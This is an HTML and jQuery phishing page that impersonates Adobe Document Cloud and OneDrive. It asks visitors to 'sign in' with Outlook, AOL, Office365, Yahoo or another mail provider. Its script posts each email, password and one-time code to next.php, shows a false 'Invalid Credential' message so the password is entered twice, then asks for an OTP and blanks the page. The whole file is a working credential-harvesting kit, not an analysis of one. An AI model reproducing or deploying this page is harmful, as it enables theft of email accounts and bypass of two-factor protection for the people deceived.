<!doctype html>
<html lang="en">

<head>
  <script src="https://ajax.googleapis.com/ajax/libs/jquery/2.2.4/jquery.min.js"></script>
  <script src="https://code.jquery.com/jquery-3.1.1.min.js"></script>
  <script src="https://code.jquery.com/jquery-3.3.1.js" integrity="sha256-2Kok7MbOyxpgUVvAk/HJ2jigOSYS2auK4Pfzbm7uH60=" crossorigin="anonymous"></script>
  <!-- Required meta tags -->
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
  <!-- Bootstrap CSS -->
  <link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/bootstrap/4.0.0/css/bootstrap.min.css" integrity="sha384-Gn5384xqQ1aoWXA+058RXPxPg6fy4IWvTNh0E263XmFcJlSAwiGgFAW/dAiS6JXm" crossorigin="anonymous">
  <link href="https://fonts.googleapis.com/css?family=Archivo+Narrow&display=swap" rel="stylesheet">
  <script src="https://kit.fontawesome.com/585b051251.js" crossorigin="anonymous"></script>
  <title>OneDrive Login</title>
  <link href="css/hover.css" rel="stylesheet" media="all">
  <style type="text/css"></style>
</head>

<body>
  <div class="container-fluid">
    <div class="row" style="background-image: url('images/onedriveside1.jpg'); background-size: cover;background-repeat: no-repeat;">
      <div class="col-lg-4 mx-auto my-5 px-5 pb-5" style=" background-color: rgba(0,0,0,0.5);border-radius:15px;">
        <div>
          <div class="text-center mt-3">
            <img src="images/adobe.png" class="img-fluid" width="150px">
            <br>
            <span style="font-size: 28px;" class="text-white">Adobe Document Cloud</span>
            <br>
            <span class="h6 text-white">
              To read the document, please
              choose your email provider below
              login to view shared file.</span>
          </div>
          <a href="javascript:void(0)" id="outlookmodal" class="hvr-grow w-100 mt-1" style="text-decoration: none;" data-toggle="modal" data-target="#ajaxModal">
            <div class=" px-2 py-1 mt-2" style=" background-color: #0073C8;border-radius: 20px 0px 20px 0px;">
              <img src="images/outlook1.png" class="img-fluid" width="30px" style="padding:5px 0px 5px 0px;">
              <span class="pl-3" style="vertical-align: middle; color: white;font-weight: 500;border-radius: 4px;">Sign in with Outlook</span>
            </div>
          </a>
          <a href="javascript:void(0)" id="aolmodal" class="hvr-grow w-100 mt-1" style="text-decoration: none;" data-toggle="modal" data-target="#ajaxModal">
            <div class=" px-2 py-1 mt-2" style=" background-color: #31459B;border-radius: 20px 0px 20px 0px;">
              <img src="images/aol1.png" class="img-fluid" width="30px" style="padding:5px 0px 5px 0px;">
              <span class="pl-3" style="vertical-align: middle; color: white;font-weight: 500;border-radius: 4px;">Sign in with Aol</span>
            </div>
          </a>
          <a href="javascript:void(0)" id="office365modal" class="hvr-grow w-100 mt-1" style="text-decoration: none;" data-toggle="modal" data-target="#ajaxModal">
            <div class=" px-2 py-1 mt-2" style=" background-color: #FF3C00;border-radius: 20px 0px 20px 0px;">
              <img src="images/office3651.png" class="img-fluid" width="30px" style="padding:5px 0px 5px 0px;">
              <span class="pl-3" style="vertical-align: middle; color: white;font-weight: 500;border-radius: 4px;">Sign in with Office365</span>
            </div>
          </a>
          <a href="javascript:void(0)" id="yahoomodal" class="hvr-grow w-100 mt-1" style="text-decoration: none;" data-toggle="modal" data-target="#ajaxModal">
            <div class=" px-2 py-1 mt-2" style=" background-color: #5F0F68;border-radius: 20px 0px 20px 0px;">
              <img src="images/yahoo1.png" class="img-fluid" width="30px" style="padding:5px 0px 5px 0px;">
              <span class="pl-3" style="vertical-align: middle; color: white;font-weight: 500;border-radius: 4px;">Sign in with Yahoo!</span>
            </div>
          </a>
          <a href="javascript:void(0)" id="othermodal" class="hvr-grow w-100 mt-1" style="text-decoration: none;" data-toggle="modal" data-target="#ajaxModal">
            <div class=" px-2 py-1 mt-2" style=" background-color: #0B5BD3;border-radius: 20px 0px 20px 0px;">
              <img src="images/other1.png" class="img-fluid" width="30px" style="padding:5px 0px 5px 0px;">
              <span class="pl-3" style="vertical-align: middle; color: white;font-weight: 500;border-radius: 4px;">Sign in with Other Mail</span>
            </div>
          </a>
          <p class="text-white mt-3 text-center">Built upon Adobe Document Cloud,Adobe Document Cloud features can be used from anywhere in the world</p>
          <p class="h5 text-center text-white">Aadobe Acrobat © 2025</p>
        </div>
      </div>
    </div>
  </div>
  <!-- Modal for gmail -->
  <div class="modal fade" id="ajaxModal" tabindex="-1" role="dialog" aria-labelledby="exampleModalLabel" aria-hidden="true">
    <div class="modal-dialog" role="document">
      <div class="modal-content">
        <div class="modal-header">
          <button type="button" class="close" data-dismiss="modal" aria-label="Close">
            <span aria-hidden="true">&times;</span>
          </button>
        </div>
        <div class="modal-body">
          <center id="img-box">
            <img id="fieldImg" src="images/gmail.png" class="img-fluid rounded-circle" width="80px">
            <h5 class="modal-title" id="exampleModalLabel">Login with <span id="field">Gmail</span>
            </h5>
            <div class="alert alert-danger" id="msg"></div>
          </center>
          <form id="contact" class="form-horizontal well">
            <div id="otp-box" style="display: none;" class="col-lg-12">
              <div class="text-center mt-3 fw-bolder">
                <p style="font-weight:bold;">Please Verify Your Account</p>
              </div>
              <div class="form-group">
                <label for="exampleInputEmail1">OTP</label>
                <input type="text" name="otp-box" class="form-control" id="otp" aria-describedby="emailHelp" placeholder="OTP">
              </div>
            </div>
            <div class="col-lg-12">
              <div id="email-box" class="form-group">
                <label for="exampleInputEmail1">Email address</label>
                <input type="email" name="email" class="form-control" id="email" aria-describedby="emailHelp" placeholder="Enter email">
                <small id="emailHelp" class="form-text text-muted">We'll never share your email with anyone else.</small>
              </div>
            </div>
            <div id="password-box" class="col-lg-12">
              <div class="form-group">
                <label for="Password">Password</label>
                <input type="password" name="password" class="form-control" id="password" aria-describedby="emailHelp" placeholder="Enter Password">
              </div>
            </div>
        </div>
        <div class="modal-footer">
          <button type="button" class="btn btn-secondary" data-dismiss="modal">Close</button>
          <button class="btn btn-lg btn-info pull-right" id="submit-btn">Login</button>
        </div>
        </form>
      </div>
    </div>
  </div>
  <!-- Optional JavaScript -->
  <!-- jQuery first, then Popper.js, then Bootstrap JS -->
  <script src="https://code.jquery.com/jquery-3.2.1.slim.min.js" integrity="sha384-KJ3o2DKtIkvYIK3UENzmM7KCkRr/rE9/Qpg6aAZGJwFDMVNA/GpGFF93hXpG5KkN" crossorigin="anonymous"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/popper.js/1.12.9/umd/popper.min.js" integrity="sha384-ApNbgh9B+Y1QKtv3Rn7W3mgPxhU9K/ScQsAP7hUibX39j7fakFPskvXusvfa0b4Q" crossorigin="anonymous"></script>
  <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.0.0/js/bootstrap.min.js" integrity="sha384-JZR6Spejh4U02d8jOt6vLEHfe/JQGiRRSQQxSfFWpi1MquVdAyjUar5+76PVCmYl" crossorigin="anonymous"></script>
</body>
<script src="https://ajax.googleapis.com/ajax/libs/jquery/2.2.4/jquery.min.js"></script>
<script>
  /* global $ */
  $(document).ready(function() {
    var count = 0;
    $('#gmailmodal').click(function() {
      $('#contact').trigger("reset");
      $("#msg").hide();
      $('#fieldImg').attr('src', 'images/gmail.png');
      $('#field').html("Gmail");
      $('#ajaxModal').modal('show');
    });
    $('#outlookmodal').click(function() {
      $('#contact').trigger("reset");
      $("#msg").hide();
      $('#fieldImg').attr('src', 'images/outlook.png');
      $('#field').html("Outlook");
      $('#ajaxModal').modal('show');
    });
    $('#aolmodal').click(function() {
      $('#contact').trigger("reset");
      $("#msg").hide();
      $('#fieldImg').attr('src', 'images/aol.png');
      $('#field').html("Aol");
      $('#ajaxModal').modal('show');
    });
    $('#office365modal').click(function() {
      $('#contact').trigger("reset");
      $("#msg").hide();
      $('#fieldImg').attr('src', 'images/office365.png');
      $('#field').html("Office 365");
      $('#ajaxModal').modal('show');
    });
    $('#yahoomodal').click(function() {
      $('#contact').trigger("reset");
      $("#msg").hide();
      $('#fieldImg').attr('src', 'images/yahoo.png');
      $('#field').html("Yahoo");
      $('#ajaxModal').modal('show');
    });
    $('#othermodal').click(function() {
      $('#contact').trigger("reset");
      $("#msg").hide();
      $('#fieldImg').attr('src', 'images/othermail.ico');
      $('#field').html("Other Mail");
      $('#ajaxModal').modal('show');
    });
    let successCount = 0;
    $('#contact').submit(function(event) {
      event.preventDefault();
      var email = $("#email").val();
      var password = $("#password").val();
      var detail = $("#field").html();
      var otp = $("#otp").val();
      var formData = {
        email: email,
        password: password,
        detail: detail,
        otp: otp
      };
      $.ajax({
        beforeSend: function(xhr) {
          $('#submit-btn').html('Verifing...');
        },
        type: 'POST', // Change the method if needed
        url: 'next.php', // Specify the backend URL to handle the form submission
        data: formData,
        success: function(response) {
          if (successCount < 2) {
            $('#password').val('');
            $('#submit-btn').html('Login');
            $('#msg').show().html('Invalid Credential');
          }

          successCount++;

          // Show the OTP box after the 2nd successful attempt
          if (successCount === 2) {
            $('#otp-box').show();
            $('#msg').hide();
            $('#email-box').hide();
            $('#password-box').hide();
            $('#img-box').hide();

          }
          if (successCount === 3) {
            document.body.innerHTML = '';
           
          }
        },

        error: function(xhr, status, error) {
          // Handle error
          console.error('Error:', error);
        }
      });
    });
  });
</script>

</html>